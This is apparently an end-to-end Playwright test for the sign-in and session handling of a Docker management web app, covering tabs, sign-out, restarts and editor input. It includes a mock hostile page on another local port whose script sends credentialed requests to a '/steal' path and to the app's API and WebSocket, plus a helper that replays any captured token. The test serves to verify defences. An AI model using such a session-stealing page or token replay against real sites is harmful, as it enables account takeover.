// Sign-in in real browsers: what can a page on another port of this machine (a lab container) get, and does using DAC stay easy?
// Real DAC server on a fake Engine, own data folder. Usage: npm run build && node tests/e2e/session-check.ts [--port 7541] [--browsers chromium,firefox]
// (firefox: npx playwright install firefox)
import * as pw from '@playwright/test';
import { spawn, type ChildProcess } from 'node:child_process';
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import http from 'node:http';
import { tmpdir } from 'node:os';
import { join } from 'node:path';

const arg = (k: string, d: string) => { const i = process.argv.indexOf('--' + k); return i > 0 ? process.argv[i + 1] : d; };
const port = +arg('port', '7541'), evilPort = port + 1, root = join(import.meta.dirname, '../..'), tmp = mkdtempSync(join(tmpdir(), 'dac-sess-'));
const sleep = (ms: number) => new Promise((r) => setTimeout(r, ms));
const until = async (f: () => unknown, ms = 8000) => { for (const end = Date.now() + ms; Date.now() < end; await sleep(100)) if (await Promise.resolve().then(f).catch(() => false)) return true; return false; };
let bad = 0, n = 0;
const check = (name: string, ok: unknown, detail: unknown = '') => { n++; if (!ok) bad++; console.log(`${ok ? 'PASS' : 'FAIL'}  ${name}${ok || !detail ? '' : '\n      ' + String(detail).slice(0, 300)}`); };
const kids: ChildProcess[] = [];
process.on('exit', () => { kids.forEach((k) => k.kill()); rmSync(tmp, { recursive: true, force: true }); });

mkdirSync(join(tmp, 'data'), { mode: 0o700 }); mkdirSync(join(tmp, 'ws/lab'), { recursive: true });
writeFileSync(join(tmp, 'data/token'), 'a'.repeat(48), { mode: 0o600 }); // an installation of v0.3.0
const LAB = 'name: lab\nservices:\n  web:\n    image: nginx:alpine\n'; writeFileSync(join(tmp, 'ws/lab/compose.yaml'), LAB);
const sock = join(tmp, 'fake.sock'); kids.push(spawn(process.execPath, ['tests/fixtures/fake-engine.ts', sock], { cwd: root, stdio: 'ignore' })); await until(() => existsSync(sock));
const base = `http://127.0.0.1:${port}`;
const start = async () => {
  const p = spawn(process.execPath, ['apps/server/main.ts'], { cwd: root, stdio: 'ignore', env: { ...process.env, DAC_OPEN_BROWSER: '0', DAC_PORT: String(port), DAC_DOCKER_SOCK: sock, DAC_DATA_DIR: join(tmp, 'data'), DAC_DB: join(tmp, 'data/dac.db'), DAC_WORKSPACE: join(tmp, 'ws'), DOCKER_CONFIG: join(tmp, 'cfg') } });
  kids.push(p); if (!await until(() => fetch(base).then(() => true))) throw new Error('DAC did not start'); return p;
};
let dac = await start();
const token = () => readFileSync(join(tmp, 'data/token'), 'utf8').trim();

// the lab page: records every header it gets, and sends the visitor on to DAC's host name on its own port to look "same-site"
let seen: string[] = [];
const evil = http.createServer((q, r) => { seen.push(JSON.stringify(q.headers)); r.setHeader('Content-Type', 'text/html'); r.end(q.url === '/steal' ? '' : `<script>
  fetch('/steal', { credentials: 'include' });
  fetch('${base}/api/status', { credentials: 'include' }).then((x) => x.text()).then((t) => { document.title = 'READ ' + t.slice(0, 20); }, () => {});
  const w = new WebSocket('${base.replace('http', 'ws')}/ws/events'); w.onopen = () => { document.title = 'WS'; };</script><p>lab</p>`); }).listen(evilPort, '127.0.0.1');
const replay = async (value: string) => (await Promise.all([['Cookie', `dac_token=${value}`], ['Authorization', `Bearer ${value}`]].map(([k, v]) => fetch(`${base}/api/settings`, { headers: { [k]: v } })))).some((r) => r.status === 200);

for (const name of arg('browsers', 'chromium,firefox').split(',') as ('chromium' | 'firefox')[]) {
  const b = await pw[name].launch(), c = await b.newContext({ viewport: { width: 1280, height: 800 } }), p = await c.newPage(); const out = (q: pw.Page) => q.locator('.signin').isVisible();
  let late = false; await c.route('**/api/status*', async (r) => { if (!late) return r.continue(); const x = await r.fetch(); await sleep(2500); await r.fulfill({ response: x }).catch(() => {}); }); // late = a slow answer to a request sent before signing in again
  const visited: string[] = []; p.on('framenavigated', (f) => visited.push(f.url()));
  console.log(`── ${name} ${b.version()}`);
  await p.goto(`${base}/#/containers`); check('not signed in → told to open the access address', await until(() => out(p)));
  await p.goto(`${base}/?token=${token()}`); check('access address → signed in, Engine state shown', await until(async () => (await p.locator('.hs-engine').count()) > 0 && !await out(p)), p.url());
  check('the address kept in the history is worth nothing', !(await p.evaluate(() => location.href)).includes('login=') && !visited.some((u) => u.includes(token())), p.url());
  const key = await p.evaluate(() => localStorage.getItem('dac.session') ?? '');

  seen = []; const lab = await c.newPage(); await lab.goto(`http://127.0.0.1:${evilPort}/`); await sleep(1200);
  const got = [...new Set(seen.flatMap((h) => h.match(/[a-f0-9]{48,}/g) ?? []))];
  check('a page on another port receives no credential', seen.length >= 2 && got.length === 0, got.length ? `${got.length} secret(s) received; opens DAC: ${(await Promise.all(got.map(replay))).some(Boolean)}` : seen.length);
  check('… cannot read the key, the API or a WebSocket', (await lab.evaluate(() => localStorage.getItem('dac.session'))) === null && (await lab.title()) === '', await lab.title()); await lab.close();

  const t2 = await c.newPage(); await t2.goto(`${base}/#/containers/dac-web`); check('another tab is signed in', await until(async () => (await t2.locator('.hn-main h1').count()) > 0 && !await out(t2)));
  const ws = t2.waitForEvent('websocket', { timeout: 8000 }).then((w) => w.waitForEvent('framereceived', { timeout: 8000 })).then(() => true, () => false);
  await t2.goto(`${base}/#/containers/dac-web/logs`); check('live logs (WebSocket) work', await ws);
  dac.kill(); await until(() => dac.exitCode !== null || dac.signalCode); dac = await start(); await p.reload(); check('still signed in after a DAC restart', await until(async () => (await p.locator('.hs-engine').count()) > 0) && !await out(p));

  // sign out in one tab while the other has unsaved text
  await p.goto(`${base}/#/compose/lab`); await p.locator('.cm-content', { hasText: 'nginx' }).waitFor();
  writeFileSync(join(tmp, 'ws/lab/compose.yaml'), `${LAB}# disk ${name}\n`); check('editor: a change on disk is shown', await until(async () => (await p.locator('.cm-content').innerText()).includes(`# disk ${name}`)));
  await p.locator('.cm-content').click(); await p.keyboard.press('Control+End');
  // input that arrives faster than React renders: once lost up to half of the characters
  const fast = 'abcdefghijklmnopqrstuvwxyz'.repeat(4); await p.evaluate((t) => new Promise<void>((done) => { const ch = new MessageChannel(); let i = 0; ch.port1.onmessage = () => { if (i === t.length) return done(); document.execCommand('insertText', false, t[i++]); ch.port2.postMessage(0); }; ch.port2.postMessage(0); }), fast);
  await sleep(500); const kept = (await p.locator('.cm-content').innerText()).replace(/\n/g, ''); check('editor: fast typing loses nothing', kept.endsWith(fast), kept.slice(-fast.length));
  writeFileSync(join(tmp, 'ws/lab/compose.yaml'), `${LAB}# other ${name}\n`); await p.locator('button', { hasText: '디스크 내용 불러오기' }).click({ timeout: 8000 }).catch(() => {});
  check('editor: "load from disk" replaces the typed text', await until(async () => { const t = await p.locator('.cm-content').innerText(); return t.includes(`# other ${name}`) && !t.includes(fast); }));
  await p.locator('.cm-content').click(); await p.keyboard.press('Control+End');
  await p.keyboard.type('# unsaved'); const typed = JSON.stringify(await p.locator('.cm-content').innerText());
  check('… (text typed)', typed.includes('# unsaved'), typed);
  await t2.goto(`${base}/#/settings`); await t2.locator('button', { hasText: /^로그아웃$/ }).click();
  check('log out: both tabs say so, the key is dead and gone', await until(async () => await out(t2) && await out(p)) && !await replay(key) && (await p.evaluate(() => localStorage.getItem('dac.session'))) === null);
  late = true; p.evaluate(() => (document.querySelector('.hoststrip button') as HTMLElement).click()); await sleep(400); // asks /status without a key
  await t2.goto(`${base}/?token=${token()}`); await until(async () => !await out(p)); await sleep(3000); late = false;
  check('sign in again in one tab → the other goes on with its unsaved text', !await out(p) && (await p.locator('.cm-content').innerText()).includes('# unsaved'), `still asks: ${await out(p)}, text: ${JSON.stringify(await p.locator('.cm-content').innerText())}, before: ${typed}`);
  await b.close();
}
evil.close(); console.log(`\n${n - bad}/${n} passed (real browsers and DAC server, fake Engine)`); process.exit(bad ? 1 : 0);
